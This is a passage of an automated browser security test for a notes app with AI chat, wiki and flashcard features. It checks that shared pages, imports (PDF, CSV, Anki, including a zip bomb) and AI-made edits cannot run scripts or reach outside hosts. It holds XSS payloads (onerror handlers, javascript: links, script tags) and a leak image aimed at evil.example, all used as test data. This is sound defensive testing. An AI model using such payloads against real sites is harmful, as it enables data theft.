    await page.waitForTimeout(300)
    await inspect(`preview of the page for "${title.slice(0, 20)}"`)
    const name = title.slice(0, 20)
    const [file] = await Promise.all([page.waitForEvent('download'), page.locator('.pub-side .btn.primary').click()])
    pages[name] = readFileSync(await file.path(), 'utf8')
    if (title === 'Blocks') {
      await page.locator('.pub-ways button', { hasText: 'Website' }).click()
      await page.waitForSelector('.pub-preview iframe', { timeout: 20000 })
      const [zip] = await Promise.all([page.waitForEvent('download'), page.locator('.pub-side .btn.primary').click()])
      const files = unzipSync(readFileSync(await zip.path()))
      check(Object.keys(files).every((f) => /^[\w.-]+$/.test(f) && !f.includes('..')), 'the names in the ZIP file are plain')
      for (const f in files) if (f.endsWith('.html')) pages[`website/${f}`] = strFromU8(files[f])
    }
    await page.keyboard.press('Escape')
  }
  const reader = await browser.newContext({ bypassCSP: true, viewport: { width: 390, height: 800 } })
  const inspectPage = async (view, where) => {
    const bad = await view.evaluate(() => [
      ...(window.__xss ? ['a script ran'] : []),
      ...[...document.querySelectorAll('script, iframe, object, embed, base, form, link, video, audio, foreignObject script, meta[http-equiv=refresh]')].map((e) => e.outerHTML.slice(0, 120)),
      ...[...document.querySelectorAll('*')].flatMap((e) => [...e.attributes].filter((a) => /^on/i.test(a.name) || (/^(xlink:)?(href|src|action)$/i.test(a.name) && !/^(https?:|mailto:|tel:|#|[\w-]+\.html|data:image\/)/i.test(a.value))).map((a) => `${a.name}=${a.value.slice(0, 80)}`)),
    ])
    check(!bad.length, `${where}${bad.length ? ': ' + bad.join(' | ') : ''}`)
  }
  for (const [name, html] of Object.entries(pages)) {
    const view = await reader.newPage()
    const outside = []
    view.on('request', (r) => /^https?:|^file:/.test(r.url()) && outside.push(r.url()))
    view.on('dialog', (d) => (problems.push(`dialog: ${d.message()}`), d.dismiss()))
    const at = join(dir, 'page.html')
    writeFileSync(at, html)
    await view.goto(`file://${at}`)
    for (const d of await view.locator('details > summary').all()) await d.click({ timeout: 300 }).catch(() => {})
    await view.waitForTimeout(200)
    await inspectPage(view, `saved page "${name}"`)
    check(outside.length === 1, `saved page "${name}" loads nothing from elsewhere${outside.length === 1 ? '' : ': ' + outside.slice(1).join(' ')}`)
    check(!html.includes(dir), `saved page "${name}" names no folder`)
    await view.close()
  }

  // shared pages: even a page made to attack must not reach the notes of the person who opens it
  const shared = `http://127.0.0.1:${port + 3}`
  const login = await fetch(`${shared}/api/auth/login`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ password: PASSWORD }) })
  check(login.ok, 'signed in to the server with a password')
  const cookie = login.headers.get('set-cookie').split(';')[0]
  const ask = async (path, method, body) => {
    const r = await fetch(`${shared}/api${path}`, { method, headers: { 'Content-Type': 'application/json', cookie }, body: JSON.stringify(body) })
    if (!r.ok) throw new Error(`${path}: ${r.status} ${await r.text()}`)
    return r.json()
  }
  const note = await ask('/notes', 'POST', { title: 'Shared', markdown: 'x' })
  await ask('/shares', 'PUT', { enabled: true })
  const attack = `<!doctype html><title>x</title><body>${HTML.join('')}<script>${JS};fetch('/api/notes',{method:'POST',body:'{"title":"written by a page"}'})</script><img src="/uploads/x.png"><img src="http://evil.example/leak.png"><form action="/api/notes" method="post"><button id="send">x</button></form><iframe src="/"></iframe>`
  // the owner, signed in, opens the page: the worst case
  const owner = await browser.newContext({ bypassCSP: false })
  await owner.addCookies([{ name: cookie.split('=')[0], value: cookie.slice(cookie.indexOf('=') + 1), url: shared }])
  for (const [name, html] of Object.entries({ attack, Raw: pages.Raw, Diagrams: pages.Diagrams })) {
    const { path } = await ask('/shares', 'POST', { note_id: note.id, title: name, html, version: 0 })
    const view = await owner.newPage()
    const asked = []
    view.on('request', (r) => /^https?:/.test(r.url()) && asked.push(r.url()))
    const answer = await view.goto(shared + path)
    check(answer.status() === 200, `shared page "${name}" opens`)
    await view.locator('#send').click({ timeout: 500, noWaitAfter: true }).catch(() => {})
    await view.waitForTimeout(400)
    check(!(await view.evaluate(() => window.__xss)), `shared page "${name}" runs nothing`)
    if (name !== 'attack') check(asked.length === 1, `shared page "${name}" loads nothing else`)
    check(view.url() === shared + path, `shared page "${name}" sends nothing and leads nowhere`)
    await view.close()
  }
  const kept = await fetch(`${shared}/api/tree`, { headers: { cookie } }).then((r) => r.json())
  check(kept.notes.length === 1, 'shared pages cannot write notes')
  check((await fetch(`${shared}/api/tree`)).status === 401, 'without the password there are still no notes')
  check(guarded.exitCode === null, 'the server with the shared pages is still running')

  // questions to notes and PDFs
  await page.goto(base)
  await page.locator('.nav-item', { hasText: 'Ask' }).click()
  await page.locator('.ask-top button').first().click()
  await inspect('list of conversations')
  await page.locator('.ask-history-open').click()
  await page.waitForSelector('.ask-answer .md')
  await inspect('saved conversation')
  await page.locator('.ask-answer .cite').first().click()
  await page.waitForSelector('.pdf-viewer canvas')
  await page.waitForFunction(() => document.querySelector('.pdf-page canvas')?.width > 300 && !document.querySelector('.pdf-page .muted'), null, { timeout: 8000 }).catch(() => {})
  await page.waitForTimeout(500)
  check(await page.locator('.pdf-page canvas').evaluate((c) => c.getContext('2d').getImageData(0, 0, c.width, c.height).data.some((v, i) => i % 4 === 0 && v < 100)), 'the PDF viewer draws the page')
  await inspect('PDF viewer')

  // taking over the highlights of another program, a comment, a card written by the AI
  const askedByPdf = requests.length
  await page.locator('.pdf-notice .btn', { hasText: 'Import highlights' }).click()
  await page.locator('[aria-label="Contents and highlights"]').click()
  await page.locator('.pdf-tabs button', { hasText: 'Contents' }).click()
  check((await page.locator('.pdf-entry').count()) > 0, 'a looping table of contents is shown')
  await page.locator('.pdf-entry').first().click()
  await inspect('contents of the PDF')
  await page.locator('.pdf-tabs button', { hasText: 'Highlights' }).click()
  await page.locator('.pdf-entry.mark').first().click()
  check((await page.locator('.pdf-sheet textarea').inputValue()).includes('<img'), 'a highlight of another program comes with its comment')
  await inspect('highlight')
  await page.locator('.pdf-sheet button', { hasText: 'Make a flashcard' }).click()
  await page.locator('.pdf-ai button').click()
  await page.waitForFunction(() => document.querySelector('.ask-cards textarea')?.value.includes('<img'), null, { timeout: 8000 })
  await page.locator('.ask-cards .btn.primary').click()
  await page.locator('.pdf-notice', { hasText: 'Card saved' }).waitFor()
  await inspect('card made from the PDF')
  await page.locator('.pdf-open-note').click()
  await page.waitForSelector('.ProseMirror blockquote')
  await page.waitForTimeout(800)
  check((await page.locator('.ProseMirror').innerText()).includes('Question <img'), 'the card is in the note with the highlights')
  await inspect('note with the highlights')
  check(!requests.slice(askedByPdf).some((u) => u.includes('evil.example')), 'a PDF and its cards ask no other website for anything')
  for (const title of ['PDF links', 'PDF paths']) {
    await open(title)
    const links = await page.locator('.ProseMirror a').count()
    for (let i = 0; i < links; i++) {
      await page.locator('.ProseMirror a').nth(i).click({ timeout: 2000, noWaitAfter: true }).catch(() => {})
      await page.waitForTimeout(500)
      await page.keyboard.press('Escape')
      if (page.url() !== `${base}/`) await page.goto(base).then(() => open(title))
    }
    await inspect(`opening "${title}"`)
  }
  await page.goto(base)
  await page.locator('.nav-item', { hasText: 'Ask' }).click()
  await page.locator('.ask-composer textarea').fill('needle')
  await page.keyboard.press('Enter')
  await page.waitForSelector('.ask-answer .ask-actions')
  await inspect('answer with sources')
  const before = requests.length
  await page.locator('.ask-answer button, .ask-actions button', { hasText: 'Save as note' }).first().click()
  await page.locator('.ask-actions button', { hasText: 'Saved' }).click()
  await page.waitForSelector('.ProseMirror')
  await page.waitForTimeout(1500)
  await inspect('answer saved as a note')
  check(!requests.slice(before).some((u) => u.includes('evil.example')), 'a saved answer asks no other website for anything')

  // second brain and AI wiki
  await call('/brain', 'PUT', { on: true, wiki: true, lang: 'en' })
  await call('/brain/capture', 'POST', { text: MARKDOWN })
  await call('/brain/capture', 'POST', { text: `${IMG} javascript:${JS}` })
  await page.goto(`${base}/?${new URLSearchParams({ share_title: IMG, share_text: MARKDOWN, share_url: `javascript:${JS}` })}`)
  await page.waitForSelector('.modal textarea')
  await inspect('text shared from another app')
  await page.goto(base)
  await page.locator('.nav-item', { hasText: 'Second brain' }).click()
  await page.locator('.brain-inbox .btn').waitFor()
  await inspect('overview of the second brain')
  await page.locator('.brain-inbox .btn').click()
  await page.waitForSelector('.brain-sort .ProseMirror')
  await page.waitForTimeout(1500)
  await inspect('sorting the inbox')
  await call('/wikis', 'POST', { title: 'Hostile wiki', folder: 'Hostile wiki', scope: { folders: [], notes: [old.id] } }).catch((e) => problems.push(e.message))
  const wikiFrom = requests.length
  await page.locator('.nav-item', { hasText: 'AI wiki' }).click()
  await page.locator('.brain-name', { hasText: 'Hostile wiki' }).click()
  await page.getByText('Build wiki…').click()
  await page.getByText('Send and make proposals').click()
  await page.waitForSelector('.wiki-proposals li')
  for (const b of await page.locator('.wiki-proposals .brain-name').all()) await b.click()
  await page.waitForTimeout(1500)
  check((await page.locator('.wiki-proposals').innerText()).includes('onerror'), 'the hostile answer became a proposal')
  await inspect('proposed wiki pages')
  await page.getByText('Accept all').click()
  await page.getByText('The wiki is up to date.').waitFor()
  const written = (await (await fetch(`${base}/api/notes`)).json()).filter((n) => n.path.startsWith('Hostile wiki/'))
  check(written.length >= 2, 'wiki pages are only written to the folder of the wiki')
  for (const n of written) {
    await page.locator('.wiki-page .brain-name', { hasText: n.title }).first().click()
    await page.waitForSelector('.ProseMirror')
    await page.waitForTimeout(800)
    await inspect(`wiki page "${n.title.slice(0, 20)}"`)
    await page.locator('.nav-item', { hasText: 'AI wiki' }).click() // opens the wiki looked at last
    await page.waitForSelector('.wiki-page .brain-name')
  }
  check(!requests.slice(wikiFrom).some((u) => u.includes('evil.example')), 'the wiki asks no other website for anything')

  // AI chat
  await open('Links')
  await page.locator('.ai-chip').first().click()
  await page.locator('.ai-panel textarea').fill('hello')
  await page.keyboard.press('Enter')
  await page.waitForSelector('.ai-panel .md', { timeout: 8000 }).catch(() => {})
  await page.waitForTimeout(800)
  check((await page.locator('.ai-panel .md').count()) > 0, 'the AI answer arrives, odd lines in the stream are skipped')
  await inspect('AI answer')
  const editsFrom = requests.length
  await page.goto(base)
  await call('/notes', 'POST', { title: 'Changed by the AI', markdown: `text\n\n![own](http://127.0.0.1:${port + 2}/picture.png)` })
  await page.reload()
  await open('Changed by the AI')
  await page.locator('.ai-chip').first().click()
  await page.locator('.ai-panel textarea').fill('please change it')
  await page.keyboard.press('Enter')
  await page.locator('.ai-edit:not(.pending)').nth(EDITS.length - 1).waitFor({ timeout: 20000 }).catch(() => {})
  await page.waitForTimeout(1500)
  check((await page.locator('.ai-edit:not(.pending):not(.failed)').count()) === EDITS.length, 'the AI can change a note')
  check((await page.locator('.mermaid-svg svg').count()) === 1, 'an ordinary diagram of the AI is drawn')
  check((await page.locator(`.ProseMirror img[src="http://127.0.0.1:${port + 2}/picture.png"]`).count()) === 1, 'the picture that was in the note stays')
  const sent = requests.slice(editsFrom).filter((u) => u.includes('evil.example'))
  check(!sent.length, `changes of the AI load nothing from other websites${sent.length ? ': ' + sent.join(' ') : ''}`)

  // studying
  await page.goto(base)
  await page.locator('.nav-item', { hasText: 'Study' }).click()
  await page.waitForTimeout(600)
  for (let i = 0; i < 12; i++) {
    await page.keyboard.press(i % 2 ? '3' : 'Space')
    await page.waitForTimeout(80)
  }
  await inspect('flashcards')

  // imports
  const importFile = async (source, name, buffer) => {
    await page.goto(base)
    await page.waitForSelector('.tree-row')
    await page.locator('.side-section .more > button').click()
    await page.locator('.more-menu button[title^="Import ("]').click()
    await page.locator('.dropzone input').setInputFiles({ name, mimeType: 'application/octet-stream', buffer })
    await page.waitForSelector('.import-plans', { timeout: 20000 })
    const found = await page.locator('.import-plans').evaluate((e) => e.textContent)
    check(found.includes(source), `${name} is recognised as ${source}`)
    await page.locator('.import-go .btn').click()
    await page.waitForSelector('.import-result', { timeout: 20000 })
    const result = await page.locator('.import-result').evaluate((e) => e.textContent)
    check(/imported/.test(result) && !/failed/.test(result), `import from ${source}: ${result.slice(0, 200)}`)
    await page.locator('.import-result .btn.primary').click()
    await page.waitForTimeout(500)
    await page.locator('.folder-notes button').first().click()
    await page.waitForSelector('.ProseMirror')
    await page.waitForTimeout(1500)
    await inspect(`the note imported from ${source}`)
  }
  await importFile('Anki', 'x.apkg', await apkg())
  await importFile('PDF', 'x.pdf', pdf(`<img src=x onerror=${JS}> [x]\\(javascript:1\\)`))
  await importFile('RemNote', 'x.rem', rem())
  await importFile('Notion', 'x.zip', notion())
  await importFile('Word', 'x.docx', word())
  await importFile('List of cards', 'x.csv', Buffer.from(`Question;Answer\n"<img src=x onerror=${JS}>";"[x](javascript:${JS}) <script>${JS}</script>"\n`))
  const cardCount = async () => (await (await fetch(`${base}/api/review/stats`)).json()).total
  const zstd = zstdCompressSync && ((data) => new Uint8Array(zstdCompressSync(data))) // Node 22.15
  if (zstd) {
    const cardsBefore = await cardCount()
    await importFile('Anki', 'twins.apkg', await ankiTwins(zstd))
    check((await cardCount()) - cardsBefore === 3, 'the same question with three answers is three cards')
    await page.goto(base)
    await page.waitForSelector('.tree-row')
    await page.locator('.side-section .more > button').click()
    await page.locator('.more-menu button[title^="Import ("]').click()
    await page.locator('.dropzone input').setInputFiles({ name: 'bomb.apkg', mimeType: 'application/octet-stream', buffer: await ankiBomb(zstd) })
    check(await page.getByText(/too large/).first().waitFor({ timeout: 60000 }).then(() => true, () => false), 'an Anki file that unpacks to 3 GB is refused')
  } else console.log('skip Anki files packed with zstd: this Node cannot make them')
  const { notes } = await (await fetch(`${base}/api/tree`)).json()

  // files of the vault opened directly
  for (const f of ['a.svg', 'a.html', 'a.js']) {
    const direct = await context.newPage()
    await direct.goto(`${base}/uploads/${f}`).catch(() => {}) // becomes a download
    await direct.waitForTimeout(200)
    check(!(await direct.evaluate(() => window.__xss)), `/uploads/${f} runs nothing`)
    await direct.close()
  }
  const titles = notes.map((n) => n.title)
  check(!titles.some((t) => t.startsWith('written by')), 'files in the vault cannot write notes')
  const viaImg = await page.evaluate(async () => {
    const i = new Image()
    i.src = '/uploads/a.svg'
    await i.decode().catch(() => {})
    const s = document.createElement('script')
    s.src = '/uploads/a.js'
    document.body.append(s)
    const ran = await new Promise((r) => ((s.onload = () => r(true)), (s.onerror = () => r(false))))
    const inline = document.createElement('div')
    inline.innerHTML = '<img src=x onerror="window.__inline=1">'
    document.body.append(inline)
    await new Promise((r) => setTimeout(r, 300))
    let evaluated = true
    try {
      ;(0, eval)('1')
    } catch {
      evaluated = false
    }
    return { svg: i.naturalWidth > 0, script: ran, inline: !!window.__inline, evaluated }
  })
  check(viaImg.svg, 'an SVG still shows as a picture')
  if (!withoutCsp) {
    check(!viaImg.inline, 'the policy blocks inline handlers even if sanitising fails')
    check(!viaImg.evaluated, 'the policy blocks eval')
  }
  check(!viaImg.script, 'a script from the vault cannot be loaded')
  const frame = await context.newPage()
  await frame.setContent(`<iframe src="${base}/"></iframe>`)
  await frame.waitForTimeout(500)
  check(!(await frame.frames()[1]?.evaluate(() => !!document.querySelector('#root')).catch(() => false)), 'the app cannot be put in a frame')

  const foreign = [...new Set(requests.filter((u) => /^https?:/.test(u) && !u.startsWith(base)).map((u) => new URL(u).host))]
  console.log('other hosts asked for images:', foreign.join(', ') || 'none')
  check(server.exitCode === null, 'the server is still running')
} finally {
  await browser?.close()
  outside.close()
  for (const s of [server, guarded]) {
    s.kill()
    await new Promise((r) => (s.exitCode !== null ? r() : s.once('exit', r)))
  }
  rmSync(dir, { recursive: true, force: true })
}
if (problems.length) {
  console.error(`\n${problems.length} problem(s):\n- ${problems.join('\n- ')}`)
  process.exit(1)
}
console.log('\nall security checks passed')
